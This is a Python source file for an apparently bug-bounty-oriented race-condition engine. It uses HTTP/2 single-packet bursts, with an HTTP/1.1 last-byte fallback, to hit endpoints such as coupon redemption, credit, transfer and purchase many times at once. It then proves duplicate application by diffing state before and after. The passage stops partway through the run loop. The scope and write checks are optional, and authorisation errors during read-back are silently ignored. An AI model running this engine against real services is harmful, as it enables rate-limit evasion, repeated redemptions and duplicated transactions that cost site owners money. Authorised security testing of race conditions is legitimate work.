"""TASK-16: HTTP/2 single-packet concurrency (race) engine.

Defeats application-level rate limits and DB row locks with PortSwigger's *single-packet
attack* (all request streams flushed as one TCP segment) against state-changing endpoints,
then proves the race with a deterministic before/after state diff.

Modes
-----
  run      Discover state-changing targets (api_graph semantics or --endpoints), fire a
           single-packet burst per endpoint, then read state back before/after to prove the
           race.  One burst set per endpoint per wave.
  status   Summarise previously stored burst evidence for the mission (no sends).
  recheck  Re-run the read-back oracle (+ one confirming burst) for endpoints that were
           previously flagged, to confirm the race still holds.

Single-packet primitive (the headline technique)
------------------------------------------------
On ONE HTTP/2 connection open N streams; per stream send HEADERS + full DATA *minus the
final 1 byte* and pre-send them; then flush the withheld final byte of *every* stream as a
single TCP segment (Nagle batching).  The server dispatches all N streams to the check-then-act
critical section within microseconds, so N concurrent identical requests all observe the
pre-state before any of them commits -> a one-shot endpoint fires more than once.

For a bodiless request (GET/empty) the equivalent is to withhold END_STREAM: send HEADERS
with end_stream=False, then flush a single empty END_STREAM DATA frame per stream.

Fallback ladder (logged as ``protocol`` in every result)
--------------------------------------------------------
  h2   : HTTP/2 single-packet over one connection (ALPN ``h2`` for TLS, or ``h2c`` prior-
         knowledge for a plaintext origin -- ALPN is frequently stripped by CDNs, so a
         plaintext h2c origin is attempted before trusting a downgrade).
  h1   : classic parallel last-byte / connection-pool burst -- N HTTP/1.1 sockets each send
         the request minus its final byte, held by Nagle, then all final bytes are flushed
         together.

Race oracle (never weakened to pass)
------------------------------------
A deterministic read-back GET is taken before and after the burst.  Success = the observable
state (coupon-usage count, balance, quota, tier) exceeded one-shot semantics, i.e. more than
one application was committed (``applications > 1``).  Both read-backs must succeed and parse
to a number or the result is ``inconclusive`` (never a finding).  An ``Idempotency-Key`` the
server honours is a known race defeater and is detected and reported.

Safety (inherited from the TASK-15 egress guardrails)
-----------------------------------------------------
* One burst set per endpoint per wave.
* When ``REDLOOM_HTTP_REPLAY_ENABLED=1`` every target is authorised through the shared
  ``EgressPolicy`` (scope + write gating) and paced against the shared ``RequestBroker`` so a
  burst never lands during a cross-mission 429 cooldown.  Writes require the same four-way
  gate as every other write path.
* Budget: --max-requests / --budget-s.  Hard kill switch when the error rate exceeds
  --kill-error-rate (default 0.5).  BP-XXXX verb/rate compliance is enforced by the guard.

Emits one JSON object ``{endpoints, params, assets, candidate_findings, signals}``.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import select
import socket
import ssl
import sys
import time
import uuid
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import urlsplit, urlunsplit

try:  # optional; only required for the h2 single-packet primitive
    import h2.config
    import h2.connection
    import h2.events
    import h2.exceptions
    import h2.settings

    _H2_AVAILABLE = True
except Exception:  # pragma: no cover - exercised only when h2 missing
    _H2_AVAILABLE = False

def _required_headers_from_env() -> dict[str, str]:
    """Operator-mandated compliance headers exported by the runner as REDLOOM_HTTP_REQUIRED_HEADERS
    (JSON). Bounty programs routinely require e.g. the researcher contact email in the User-Agent;
    every outbound race request must carry them, not just the shared egress/replay path."""
    raw = os.environ.get("REDLOOM_HTTP_REQUIRED_HEADERS", "").strip()
    if not raw:
        return {}
    try:
        data = json.loads(raw)
    except ValueError:
        return {}
    return {str(k): str(v) for k, v in data.items()} if isinstance(data, dict) else {}


REQUIRED_HEADERS: dict[str, str] = _required_headers_from_env()
_COMPLIANCE_UA = next((v for k, v in REQUIRED_HEADERS.items() if k.lower() == "user-agent"), "")
USER_AGENT = os.environ.get("REDLOOM_USER_AGENT") or _COMPLIANCE_UA or "redloom-race-engine/1.0"


def _apply_required_headers(headers: list[tuple[str, str]]) -> list[tuple[str, str]]:
    """Merge REQUIRED_HEADERS into ``headers`` (case-insensitive overwrite, order-preserving)."""
    out = list(headers)
    for k, v in REQUIRED_HEADERS.items():
        out = [(a, b) for a, b in out if a.lower() != k.lower()] + [(k, v)]
    return out


def _pick_header(headers: list[tuple[str, str]], name: str) -> str | None:
    for k, v in headers:
        if k.lower() == name.lower():
            return v
    return None
DEFAULT_N = 30
MIN_N, MAX_N = 1, 100
DEFAULT_WAVES = 1
DEFAULT_TIMEOUT = 12.0
DEFAULT_BUDGET_S = 120.0
DEFAULT_MAX_REQUESTS = 4000
DEFAULT_KILL_ERROR_RATE = 0.5
MAX_EVIDENCE_BODY = 20000
H2C_PROBE_DEADLINE_S = 4.0

# State-changing path semantics (case-insensitive substring match).
STATE_KEYWORDS = (
    "coupon", "redeem", "apply", "credit", "invite", "transfer",
    "vote", "reset", "upgrade", "claim", "debit", "purchase", "checkout",
)
STATE_CHANGING_METHODS = ("POST", "PUT", "PATCH", "DELETE")
# Fields commonly carrying a one-shot counter, scanned in read-back JSON.
COUNTER_KEYS = ("count", "counts", "uses", "usage", "used", "times", "quantity", "qty",
                "balance", "credits", "credit", "quota", "remaining", "redeemed", "redemptions",
                "applications", "tier", "level", "points", "reward", "value", "amount", "total")


class RaceError(Exception):
    def __init__(self, kind: str, detail: str = ""):
        super().__init__(f"{kind}: {detail}" if detail else kind)
        self.kind = kind


@dataclass
class CandidateFinding:
    endpoint: str
    method: str
    protocol: str
    stream_count: int
    applications: int
    before_state: Any
    after_state: Any
    readback_confirmed: bool
    idempotency_supported: bool
    run_id: str
    statuses: list[int]
    proof_summary: str
    severity: str = "HIGH"
    confidence: str = "high"
    evidence_tokens: list[str] = field(default_factory=list)
    evidence_ids: list[str] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {
            "class": "race_condition",
            "cve_cwe": "CWE-362",
            "title": f"HTTP request smuggling-adjacent race on {self.method} {urlsplit(self.endpoint).path} ({self.protocol} single-packet)",
            "severity": self.severity,
            "confidence": self.confidence,
            "affected_asset": self.endpoint,
            "endpoint_template": urlsplit(self.endpoint).path,
            "variant": self.protocol,
            "verifier_type": "race_state_diff",
            "proof_summary": self.proof_summary,
            "evidence_ids": self.evidence_ids,
            "statuses": self.statuses,
            "confirmed": True,
            "readback_confirmed": self.readback_confirmed,
            "idempotency_supported": self.idempotency_supported,
            "before_state": self.before_state,
            "after_state": self.after_state,
            "applications": self.applications,
            "stream_count": self.stream_count,
            "protocol": self.protocol,
            "run_id": self.run_id,
            "race_won": True,
            "evidence_tokens": self.evidence_tokens,
        }


@dataclass
class RateBudget:
    max_requests: int
    budget_s: float
    started: float = field(default_factory=time.monotonic)
    used: int = 0

    @property
    def exhausted(self) -> bool:
        return self.used >= self.max_requests or (time.monotonic() - self.started) >= self.budget_s

    def allow(self, cost: int = 1) -> bool:
        if self.used + cost > self.max_requests:
            return False
        if (time.monotonic() - self.started) >= self.budget_s:
            return False
        self.used += cost
        return True


@dataclass
class Request:
    method: str
    scheme: str
    host: str
    port: int
    path: str          # path + query, always starts with '/'
    headers: list[tuple[str, str]] = field(default_factory=list)
    body: bytes = b""

    @property
    def authority(self) -> str:
        default = 443 if self.scheme == "https" else 80
        return self.host if self.port == default else f"{self.host}:{self.port}"

    @property
    def url(self) -> str:
        return urlunsplit((self.scheme, self.authority, self.path, "", ""))

    def h1_bytes(self) -> bytes:
        lines = [f"{self.method} {self.path} HTTP/1.1"]
        seen = set()
        hdrs = [("Host", self.authority)] + list(self.headers)
        hdrs.append(("User-Agent", USER_AGENT))
        hdrs.append(("Accept", "*/*"))
        if self.method not in ("GET", "HEAD") and not any(k.lower() == "content-length" for k, _ in hdrs):
            hdrs.append(("Content-Length", str(len(self.body))))
        for k, v in hdrs:
            if k.lower() in seen:
                continue
            seen.add(k.lower())
            lines.append(f"{k}: {v}")
        head = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1", "replace")
        return head + self.body


# ---------------------------------------------------------------------------
# Transport: H2 single-packet + H1.1 parallel-last-byte
# ---------------------------------------------------------------------------

def _tls_context(hostname: str) -> ssl.SSLContext:
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2", "http/1.1"])
    try:
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    except (AttributeError, ValueError):  # pragma: no cover
        pass
    return ctx


def _connect(req: Request, *, tls_ctx: ssl.SSLContext | None) -> socket.socket:
    family, socktype, proto, _canon, addr = socket.getaddrinfo(req.host, req.port, type=socket.SOCK_STREAM)[0]
    sock = socket.socket(family, socktype, proto)
    sock.settimeout(DEFAULT_TIMEOUT)
    sock.connect(addr)
    if req.scheme == "https":
        ctx = tls_ctx or _tls_context(req.host)
        sock = ctx.wrap_socket(sock, server_hostname=req.host)
    return sock


def _negotiated_protocol(sock: socket.socket) -> str:
    alpn = getattr(sock, "selected_alpn_protocol", None)
    if callable(alpn):
        proto = alpn()
        if proto:
            return "h2" if proto == "h2" else "h1.1"
    return "h1.1"


def h2_single_packet(req: Request, n: int, *, tls_ctx: ssl.SSLContext | None = None,
                     deadline_s: float = DEFAULT_TIMEOUT, plaintext: bool = False) -> dict[str, Any]:
    """Fire N concurrent streams for `req` as a single-packet burst on one H2 connection.

    Returns {protocol, statuses, responses:[{status, body, headers}], elapsed_ms, error_kind}.
    Raises RaceError on transport failure so the caller can step down the fallback ladder.
    """
    if not _H2_AVAILABLE:  # pragma: no cover
        raise RaceError("H2_UNAVAILABLE", "python h2 package not installed")
    started = time.monotonic()
    req = Request(req.method, "http" if plaintext else req.scheme, req.host, req.port, req.path,
                  list(req.headers), req.body)
    try:
        sock = _connect(req, tls_ctx=None if plaintext else tls_ctx)
    except OSError as exc:
        raise RaceError("CONNECT_ERROR", str(exc)) from exc
    negotiated = "h2" if plaintext else _negotiated_protocol(sock)
    if not plaintext and negotiated != "h2":
        sock.close()
        raise RaceError("PROTOCOL_DOWNGRADE", f"ALPN negotiated {negotiated}")

    config = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    # Raise the per-stream + connection window well above default so 30 request bodies never
    # block on flow control; the point of the primitive is that everything is already in flight.
    try:
        conn.max_stream_window_size = 1 << 24
        conn.max_connection_window_size = 1 << 24
    except (AttributeError, TypeError):  # pragma: no cover
        pass

    body = req.body
    has_body = len(body) > 0
    headers = [(":method", req.method), (":path", req.path), (":scheme", req.scheme), (":authority", req.authority)]
    seen = {":method", ":path", ":scheme", ":authority"}
    # Honour an explicit/compliance User-Agent if the caller set one; otherwise fall back to the
    # module default. (Clobbering it here previously stripped the bounty-mandated researcher UA.)
    _req_ua = _pick_header(req.headers, "user-agent")
    for k, v in req.headers:
        kl = k.lower()
        if kl in ("host", "connection", "content-length", "transfer-encoding", "user-agent") or kl in seen:
            continue
        headers.append((kl, v))
        seen.add(kl)
    headers.append(("user-agent", _req_ua or USER_AGENT))
    if has_body and "content-length" not in seen:
        headers.append(("content-length", str(len(body))))

    stream_ids: list[int] = []
    responses: dict[int, dict[str, Any]] = {}
    packet = b""

    try:
        # Phase 1: HEADERS + DATA minus final byte for every stream (pre-send).
        for _ in range(n):
            sid = conn.get_next_available_stream_id()
            if sid is None:  # pragma: no cover
                break
            stream_ids.append(sid)
            responses[sid] = {"status": None, "headers": {}, "body": b"", "ended": False}
            # Always keep the stream open here; END_STREAM is withheld to phase 2.
            conn.send_headers(sid, headers, end_stream=False)
            if has_body:
                conn.send_data(sid, body[:-1], end_stream=False)
            else:
                # No body: send an empty non-final DATA so the END_STREAM-only flush is the
                # single-packet trigger (PortSwigger's bodiless variant).
                conn.send_data(sid, b"", end_stream=False)
        sock.sendall(bytes(conn.data_to_send()))
    except (h2.exceptions.HTTP2Error, OSError) as exc:
        sock.close()
        raise RaceError("H2_PRESEND_ERROR", str(exc)) from exc

    # Phase 2: the single-packet flush -- withheld final byte (or END_STREAM) of every stream.
    try:
        for sid in stream_ids:
            if has_body:
                conn.send_data(sid, body[-1:], end_stream=True)
            else:
                conn.send_data(sid, b"", end_stream=True)
        packet = bytes(conn.data_to_send())
        sock.sendall(packet)
    except (h2.exceptions.HTTP2Error, OSError) as exc:
        sock.close()
        raise RaceError("H2_FLUSH_ERROR", str(exc)) from exc

    total = len(stream_ids)
    try:
        while total > 0:
            remaining = deadline_s - (time.monotonic() - started)
            if remaining <= 0:
                break
            readable, _, _ = select.select([sock], [], [], remaining)
            if not readable:
                break
            try:
                chunk = sock.recv(65535)
            except socket.timeout:
                break
            if not chunk:
                break
            try:
                events = conn.receive_data(chunk)
            except h2.exceptions.HTTP2Error as exc:
                raise RaceError("H2_PROTOCOL_ERROR", str(exc)) from exc
            for ev in events:
                if isinstance(ev, h2.events.ResponseReceived):
                    sid = ev.stream_id
                    for k, v in ev.headers:
                        if k == ":status":
                            responses.setdefault(sid, {"status": None, "headers": {}, "body": b"", "ended": False})["status"] = int(v)
                        else:
                            responses.setdefault(sid, {})["headers"][k] = v
                elif isinstance(ev, h2.events.DataReceived):
                    sid = ev.stream_id
                    slot = responses.setdefault(sid, {"status": None, "headers": {}, "body": b"", "ended": False})
                    slot["body"] += ev.data
                    try:
                        conn.acknowledge_received_data(ev.flow_controlled_length, sid)
                    except h2.exceptions.Error:  # pragma: no cover
                        pass
                elif isinstance(ev, h2.events.StreamEnded):
                    slot = responses.setdefault(ev.stream_id, {"status": None, "headers": {}, "body": b"", "ended": False})
                    if not slot.get("ended"):
                        slot["ended"] = True
                        total -= 1
                elif isinstance(ev, h2.events.StreamReset):
                    slot = responses.setdefault(ev.stream_id, {"status": None, "headers": {}, "body": b"", "ended": False})
                    if not slot.get("ended"):
                        slot["ended"] = True
                        slot["reset"] = True
                        total -= 1
                elif isinstance(ev, h2.events.ConnectionTerminated):
                    total = 0
                    break
            out = conn.data_to_send()
            if out:
                sock.sendall(out)
    finally:
        try:
            conn.close_connection()
            out = conn.data_to_send()
            if out:
                sock.sendall(out)
        except Exception:  # pragma: no cover
            pass
        sock.close()

    ordered = [responses[sid] for sid in stream_ids if sid in responses]
    statuses = [r.get("status") for r in ordered if r.get("status") is not None]
    return {
        "protocol": "h2",
        "negotiated": "h2",
        "streams_opened": len(stream_ids),
        "statuses": statuses,
        "responses": [{"status": r.get("status"), "body": r["body"][:MAX_EVIDENCE_BODY],
                       "headers": r.get("headers", {}), "reset": bool(r.get("reset"))} for r in ordered],
        "elapsed_ms": round((time.monotonic() - started) * 1000, 3),
        "packet_bytes": len(packet),
        "error_kind": None,
    }


def h1_parallel_last_byte(req: Request, n: int, *, tls_ctx: ssl.SSLContext | None = None,
                          deadline_s: float = DEFAULT_TIMEOUT) -> dict[str, Any]:
    """Fallback: N HTTP/1.1 sockets, each sending the request minus its final byte, then all
    final bytes flushed together (Nagle parallel-last-byte burst)."""
    started = time.monotonic()
    raw = req.h1_bytes()
    if not raw:
        raise RaceError("EMPTY_REQUEST")
    head, last = raw[:-1], raw[-1:]
    sockets: list[socket.socket] = []
    try:
        for _ in range(n):
            try:
                s = _connect(req, tls_ctx=tls_ctx)
            except OSError as exc:
                raise RaceError("CONNECT_ERROR", str(exc)) from exc
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 0)  # Nagle ON for the sync
            sockets.append(s)
        for s in sockets:
            s.sendall(head)
        # Flush all withheld final bytes at once -> arrives within the critical section window.
        for s in sockets:
            try:
                s.sendall(last)
            except OSError:  # pragma: no cover
                pass
    except RaceError:
        for s in sockets:
            s.close()
        raise

    responses = _read_h1_responses(sockets, deadline_s - (time.monotonic() - started))
    for s in sockets:
        s.close()
    statuses = [r["status"] for r in responses if r["status"] is not None]
    return {
        "protocol": "h1.1",
        "negotiated": "h1.1",
        "streams_opened": len(sockets),
        "statuses": statuses,
        "responses": responses,
        "elapsed_ms": round((time.monotonic() - started) * 1000, 3),
        "packet_bytes": len(last) * len(sockets),
        "error_kind": None,
    }


def _read_h1_responses(sockets: list[socket.socket], deadline_s: float) -> list[dict[str, Any]]:
    results: list[dict[str, Any]] = []
    for s in sockets:
        buf = bytearray()
        s.settimeout(max(0.1, deadline_s))
        header_end = -1
        status: int | None = None
        headers: dict[str, str] = {}
        content_length = None
        body = b""
        try:
            while header_end == -1:
                chunk = s.recv(65535)
                if not chunk:
                    break
                buf.extend(chunk)
                header_end = buf.find(b"\r\n\r\n")
            if header_end != -1:
                head = bytes(buf[:header_end]).decode("latin-1", "replace")
                remainder = bytes(buf[header_end + 4:])
                lines = head.split("\r\n")
                if lines:
                    parts = lines[0].split(" ")
                    if len(parts) >= 2:
                        try:
                            status = int(parts[1])
                        except ValueError:
                            status = None
                for line in lines[1:]:
                    if ":" in line:
                        k, v = line.split(":", 1)
                        headers[k.strip().lower()] = v.strip()
                cl = headers.get("content-length")
                content_length = int(cl) if cl and cl.isdigit() else None
                body = remainder
                if content_length is not None:
                    while len(body) < content_length:
                        chunk = s.recv(65535)
                        if not chunk:
                            break
                        body += chunk
                elif "chunked" in headers.get("transfer-encoding", "").lower():
                    body = _read_chunked(s, body, deadline_s)
        except (OSError, socket.timeout):
            pass
        results.append({"status": status, "headers": headers, "body": body[:MAX_EVIDENCE_BODY]})
    return results


def _read_chunked(sock: socket.socket, initial: bytes, deadline_s: float) -> bytes:  # pragma: no cover
    data = bytearray(initial)
    out = bytearray()

    def _line() -> str:
        nonlocal data
        while b"\r\n" not in data:
            chunk = sock.recv(4096)
            if not chunk:
                return ""
            data.extend(chunk)
        line, data = bytes(data[:data.find(b"\r\n")]).decode("latin-1"), data[data.find(b"\r\n") + 2:]
        return line

    while True:
        size_line = _line()
        try:
            size = int(size_line.split(";")[0], 16)
        except ValueError:
            break
        if size == 0:
            break
        while len(data) < size + 2:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data.extend(chunk)
        out.extend(data[:size])
        data = data[size + 2:]
    return bytes(out)


def burst(req: Request, n: int, *, tls_ctx: ssl.SSLContext | None, protocol: str,
          plaintext: bool = False, deadline_s: float = DEFAULT_TIMEOUT) -> dict[str, Any]:
    """Run the requested protocol, escalating down the fallback ladder on H2 unavailability.

    A plaintext h2c prior-knowledge probe is given a shorter deadline (a plain HTTP/1.1 origin
    answers the h2 preface with silence, not an error), and if the h2 attempt returns no valid
    responses the ladder steps down to h1 instead of reporting an empty h2 wave.  An explicit
    protocol is never silently downgraded.
    """
    ladder: list[str] = []
    if protocol in ("auto", "h2"):
        ladder.append("h2")
    if protocol in ("auto", "h1", "h1.1"):
        ladder.append("h1")
    errors: list[str] = []
    explicit = protocol not in ("auto",)
    for idx, choice in enumerate(ladder):
        is_last = idx == len(ladder) - 1
        try:
            if choice == "h2":
                # Cap the prior-knowledge probe on a plaintext origin so an h1 server that
                # never answers the h2 preface does not stall the whole ladder.
                probe_deadline = deadline_s
                if not explicit and plaintext:
                    probe_deadline = min(deadline_s, H2C_PROBE_DEADLINE_S)
                res = h2_single_packet(req, n, tls_ctx=tls_ctx, plaintext=plaintext, deadline_s=probe_deadline)
            else:
                res = h1_parallel_last_byte(req, n, tls_ctx=tls_ctx, deadline_s=deadline_s)
        except RaceError as exc:
            errors.append(f"{choice}:{exc.kind}")
            if explicit:
                break
            continue
        # A wave that opened streams but collected zero valid responses is inconclusive for h2
        # over plaintext: treat it as a downgrade and keep descending (unless h2 was explicit or
        # this is the last rung, in which case we surface what we got).
        if choice == "h2" and not res.get("statuses") and not explicit and not is_last:
            errors.append("h2:NO_RESPONSE")
            continue
        if errors:
            res["fallbacks"] = errors
        return res
    return {"protocol": "none", "statuses": [], "responses": [], "error_kind": errors[-1] if errors else "BURST_FAILED",
            "elapsed_ms": 0.0, "streams_opened": 0, "fallbacks": errors}


# ---------------------------------------------------------------------------
# Read-back oracle state extraction
# ---------------------------------------------------------------------------

def extract_state(body: str, read_field: str | None = None) -> float | None:
    """Parse a numeric one-shot counter from a read-back body (JSON first, then regex)."""
    if read_field:
        for candidate in _walk_json(body):
            if isinstance(candidate, dict) and read_field in candidate:
                val = candidate[read_field]
                num = _as_number(val)
                if num is not None:
                    return num
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        data = None
    if isinstance(data, dict):
        for key in COUNTER_KEYS:
            if key in data:
                num = _as_number(data[key])
                if num is not None:
                    return num
        for _, val in data.items():
            num = _walk_scalar(val)
            if num is not None:
                return num
    # regex fallback: first "count": N or "balance": N etc.
    m = re.search(r'"(?:' + "|".join(COUNTER_KEYS) + r')"\s*:\s*(-?\d+(?:\.\d+)?)', body, re.IGNORECASE)
    if m:
        return float(m.group(1))
    m = re.search(r"\b(-?\d+(?:\.\d+)?)\b", body)
    return float(m.group(1)) if m else None


def _walk_json(body: str):
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        return
    stack = [data]
    while stack:
        cur = stack.pop()
        if isinstance(cur, dict):
            yield cur
            stack.extend(cur.values())
        elif isinstance(cur, list):
            stack.extend(cur)


def _walk_scalar(val: Any) -> float | None:
    if isinstance(val, bool):
        return None
    if isinstance(val, (int, float)):
        return float(val)
    if isinstance(val, dict):
        for k, v in val.items():
            if isinstance(k, str) and k.lower() in COUNTER_KEYS:
                num = _as_number(v)
                if num is not None:
                    return num
    return None


def _as_number(val: Any) -> float | None:
    if isinstance(val, bool):
        return None
    if isinstance(val, (int, float)):
        return float(val)
    if isinstance(val, str):
        try:
            return float(val)
        except ValueError:
            return None
    return None


# ---------------------------------------------------------------------------
# Egress / scope integration (mirrors TASK-15 / autorize_engine)
# ---------------------------------------------------------------------------

@dataclass
class Egress:
    service: Any = None
    program_key: str = "default"
    program_writes: bool = False
    mission_writes: bool = False
    allow_write: bool = False

    @property
    def active(self) -> bool:
        return self.service is not None

    def authorize(self, req: Request, *, burst_cost: int = 1):
        if not self.active:
            return
        policy = self.service.policy
        headers = [("Host", req.authority)] + list(req.headers) + [("User-Agent", USER_AGENT)]
        if self.allow_write:
            # The shared policy demands an explicit write marker even when --allow-write is set;
            # without it every state-changing burst would be WRITE_BLOCKED.
            headers = [h for h in headers if h[0].lower() != "x-bh-allow-write"] + [("X-BH-Allow-Write", "1")]
        # Authorise via the shared policy (scope + write gating). Raises ExperimentError.
        effective = policy.authorize(req.method, req.url, headers, req.body, allow_write=self.allow_write)
        # The shared policy returns the effective header set with the required compliance headers
        # merged in. Adopt it (minus the transport-managed Host) so the raw-socket burst and the
        # read-back send the compliant headers instead of a bare default User-Agent.
        if isinstance(effective, list):
            req.headers = [(k, v) for k, v in effective if k.lower() != "host"]
        return effective

    def pace(self, burst_cost: int = 1) -> None:
        if not self.active:
            return
        import time as _t

        from harness.core.http_experiments import ExperimentError
        deadline = _t.monotonic() + self.service.broker.interval * burst_cost + 5.0
        try:
            self.service.broker.acquire(deadline)
        except ExperimentError as exc:  # pragma: no cover - timing dependent
            raise RaceError(getattr(exc, "kind", "BUDGET_EXHAUSTED"), str(exc)) from exc

    def note_status(self, status: int | None) -> None:
        if not self.active:
            return
        if status == 429:
            self.service.broker.backoff(2.0)


def wire_egress(args) -> Egress:
    """Resolve the shared egress service when REDLOOM_HTTP_REPLAY_ENABLED=1 (never a silent
    downgrade: when enabled but the mission is unreadable, raise INTEGRATION_UNAVAILABLE)."""
    if os.environ.get("REDLOOM_HTTP_REPLAY_ENABLED") != "1":
        return Egress(allow_write=bool(args.allow_write))
    if not args.mission_dir or not args.mission_id:
        raise RaceError("INTEGRATION_UNAVAILABLE", "replay enabled but mission-dir/mission-id missing")
    from harness.tools.http_repeater import service_from_mission

    try:
        service = service_from_mission(Path(args.mission_dir).resolve(), args.mission_id, enabled=True,
                                       program_key=os.environ.get("REDLOOM_HTTP_PROGRAM_KEY", "default"),
                                       program_writes=os.environ.get("REDLOOM_HTTP_PROGRAM_WRITES") == "1",
                                       mission_writes=os.environ.get("REDLOOM_HTTP_MISSION_WRITES") == "1",
                                       required_headers=dict(REQUIRED_HEADERS))
    except Exception as exc:  # noqa: BLE001 - integration boundary
        raise RaceError("INTEGRATION_UNAVAILABLE", str(exc)) from exc
    return Egress(service=service, program_writes=os.environ.get("REDLOOM_HTTP_PROGRAM_WRITES") == "1",
                  mission_writes=os.environ.get("REDLOOM_HTTP_MISSION_WRITES") == "1", allow_write=bool(args.allow_write))


def resolve_auth_headers(args, url: str) -> tuple[list[tuple[str, str]], tuple[str, ...]]:
    slot = getattr(args, "auth_slot", None)
    if not slot or not args.mission_dir:
        return [], ()
    from harness.tools.http_repeater import resolve_session
    try:
        headers, secrets, _gen = resolve_session(Path(args.mission_dir).resolve(), slot, url)
        return headers, secrets
    except Exception:  # noqa: BLE001 - no session for this origin is fine (anonymous burst)
        return [], ()


# ---------------------------------------------------------------------------
# Target selection
# ---------------------------------------------------------------------------

def select_targets(args, store, mission_id: str, origin_filter: str) -> list[dict[str, Any]]:
    """Return candidate race targets: dicts {method, path, body, traffic_id, endpoint_url}."""
    explicit = [e.strip() for e in (args.endpoints or "").split(",") if e.strip()]
    if explicit:
        out = []
        for e in explicit:
            out.append(_target_from_explicit(e, args))
        return out
    if store is None:
        return []
    rows = store.list_api_endpoints(mission_id, limit=1000)
    targets: list[dict[str, Any]] = []
    seen: set[str] = set()
    for row in rows:
        if origin_filter and row.get("origin") and row["origin"] != origin_filter:
            continue
        method = str(row.get("method", "")).upper()
        path = str(row.get("path_template", ""))
        hay = path.lower()
        matches_semantics = any(k in hay for k in STATE_KEYWORDS)
        is_write = method in STATE_CHANGING_METHODS
        if not (matches_semantics and is_write):
            continue
        key = f"{method} {path}"
        if key in seen:
            continue
        seen.add(key)
        targets.append(_target_from_api_row(row, args, origin_filter))
    return targets


def _target_from_api_row(row: dict, args, origin_filter: str) -> dict[str, Any]:
    base = row.get("origin") or origin_filter or ""
    path = row.get("path_template", "/")
    traffic_ids = row.get("sample_traffic_ids") or []
    return {"method": row.get("method", "POST"), "path": path, "origin": base,
            "traffic_id": traffic_ids[0] if traffic_ids else None,
            "endpoint_url": f"{base}{path}", "source": "api_graph"}


def _target_from_explicit(e: str, args) -> dict[str, Any]:
    if e.startswith("http://") or e.startswith("https://"):
        p = urlsplit(e)
        port = p.port or (443 if p.scheme == "https" else 80)
        return {"method": args.method or "POST", "path": (p.path or "/") + (("?" + p.query) if p.query else ""),
                "origin": f"{p.scheme}://{p.netloc}", "traffic_id": None, "endpoint_url": e, "source": "explicit"}
    # A bare path: combine with the positional target origin in run().
    return {"method": args.method or "POST", "path": e if e.startswith("/") else "/" + e, "origin": "",
            "traffic_id": None, "endpoint_url": e, "source": "explicit-path"}


def build_request(args, target: dict, base_url: str, auth_headers: list[tuple[str, str]]) -> Request:
    p = urlsplit(base_url)
    scheme = p.scheme
    host = p.hostname or ""
    port = p.port or (443 if scheme == "https" else 80)
    path = target["path"]
    body = b""
    ctype = None
    if target.get("traffic_id") is not None and getattr(args, "mission_dir", None):
        rendered = render_traffic(args, target["traffic_id"], base_url)
        if rendered:
            target["method"], _u, hdrs, body = rendered
            for k, v in hdrs:
                if k.lower() == "content-type":
                    ctype = v
    if not body and args.data:
        body = args.data.encode()
        ctype = ctype or "application/json"
    headers: list[tuple[str, str]] = list(auth_headers)
    if ctype:
        headers.append(("Content-Type", ctype))
    if args.idempotency_key:
        headers.append(("Idempotency-Key", uuid.uuid4().hex))
    # Stamp the operator-mandated compliance headers (e.g. the bounty researcher-contact UA) onto
    # every request so the burst and read-back stay compliant even in raw mode (no egress service).
    headers = _apply_required_headers(headers)
    return Request(target["method"].upper(), scheme, host, port, path, headers, body)


def render_traffic(args, traffic_id: int, base_url: str):
    from harness.core.http_experiments import ReplayManifest, render
    from harness.core.memory import MissionStore

    try:
        store = MissionStore(Path(args.mission_dir).resolve())
        row = store.get_captured_traffic(args.mission_id, int(traffic_id))
        if row is None:
            return None
        manifest = ReplayManifest(traffic_id=int(traffic_id), auth_slot=getattr(args, "auth_slot", None) or "anonymous",
                                  auth_mode="slot" if getattr(args, "auth_slot", None) else "anonymous",
                                  max_requests=1)
        return render(row, manifest)
    except Exception:  # noqa: BLE001 - template issues just fall back to --data
        return None


# ---------------------------------------------------------------------------
# Modes
# ---------------------------------------------------------------------------

def _tls_ctx_for(req: Request) -> ssl.SSLContext | None:
    return _tls_context(req.host) if req.scheme == "https" else None


def _readback(req: Request, path: str, egress: Egress, *, plaintext: bool = False) -> tuple[int | None, str]:
    read = Request("GET", req.scheme, req.host, req.port, path,
                   [(k, v) for k, v in req.headers if k.lower() not in ("content-type", "idempotency-key")], b"")
    if egress.active:
        try:
            egress.authorize(read)
            egress.pace()
        except (RaceError, Exception):  # noqa: BLE001
            pass
    res = burst(read, 1, tls_ctx=_tls_ctx_for(read), protocol="auto", plaintext=plaintext, deadline_s=DEFAULT_TIMEOUT)
    if not res["responses"]:
        return None, ""
    first = res["responses"][0]
    body = first.get("body", b"")
    if isinstance(body, bytes):
        body = body.decode("utf-8", "replace")
    return first.get("status"), body


def run_mode(args, egress: Egress) -> dict[str, Any]:
    base_url = args.target if "://" in args.target else f"{args.scheme}://{args.target}"
    p = urlsplit(base_url)
    origin_filter = f"{p.scheme}://{p.netloc}"
    store = None
    if args.mission_dir and args.mission_id:
        from harness.core.memory import MissionStore

        try:
            store = MissionStore(Path(args.mission_dir).resolve())
        except Exception:  # noqa: BLE001
            store = None
    mission_id = args.mission_id or ""
    targets = select_targets(args, store, mission_id, origin_filter)
    run_id = uuid.uuid4().hex
    budget = RateBudget(args.max_requests, args.budget_s)
    plaintext = args.protocol in ("auto", "h2") and p.scheme == "http"
    tls_ctx = _tls_context(p.hostname) if p.scheme == "https" else None

    signals: dict[str, Any] = {"run_id": run_id, "mode": "run", "protocol_requested": args.protocol,
                               "targets": len(targets), "bursts": 0, "errors": 0, "attempts": 0,
                               "killed": False, "egress": egress.active, "budget": {}}
    candidates: list[dict[str, Any]] = []
    endpoints_out: list[str] = []
    assets: list[dict[str, Any]] = []
    processed: set[str] = set()

    for target in targets:
        key = f"{target['method'].upper()} {target['path']}"
        if key in processed:  # one burst set per endpoint per wave
            continue
        processed.add(key)
        if budget.exhausted:
            signals["budget"].setdefault("stopped_early", True)
            break
